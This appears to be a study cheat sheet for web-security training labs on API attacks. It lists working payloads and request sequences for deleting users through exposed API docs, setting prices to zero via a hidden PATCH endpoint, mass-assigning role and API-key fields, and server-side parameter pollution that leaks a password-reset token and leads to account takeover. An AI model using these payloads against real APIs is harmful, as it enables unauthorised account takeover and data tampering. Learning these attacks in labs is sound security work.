# API testing

[< Back to all topics](../README.md)

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| Exploiting an API endpoint using documentation | `/api` docs | Browse exposed docs, then `DELETE /api/user/carlos` (or similar) | Documented endpoints expose unsafe methods |
| Finding and exploiting an unused API endpoint | product API | Probe methods/paths; `PATCH /api/products/1/price` with `{"price":0}` | Hidden/unused endpoint lacks proper controls |
| Mass assignment vulnerability | `POST /change-email` JSON | Add leaked fields (`roleid`, `apikey`) to the JSON body | `User.update(request.body)` binds every field, no authz check |
| Server-side parameter pollution in a query string | `POST /forgot-password`, `username` | `username=administrator%26field=reset_token%23` (`&field=reset_token#`) | Injects into a back-end query; overrides `field`, truncates with `#`, leaks reset token |

## Notes

### Mass assignment
- Recon: the response leaks the full user object (`username`, `email`, `apikey`, `roleid`) ; those are the fields to inject.

### Server-side parameter pollution
- URL-encode separators so they survive into the back-end query: `&`→`%26`, `#`→`%23`, `=`→`%3d`.
- Step 2: `GET /forgot-password?temp-forgot-password-token=<token>`, then `POST` with body `temp-forgot-password-token=<token>&username=<victim>&new-password-1=X&new-password-2=X` → `302 /` → log in.
- Recon: append `%26`/`%23`/`%3d` and watch for changed/verbose responses or new fields.
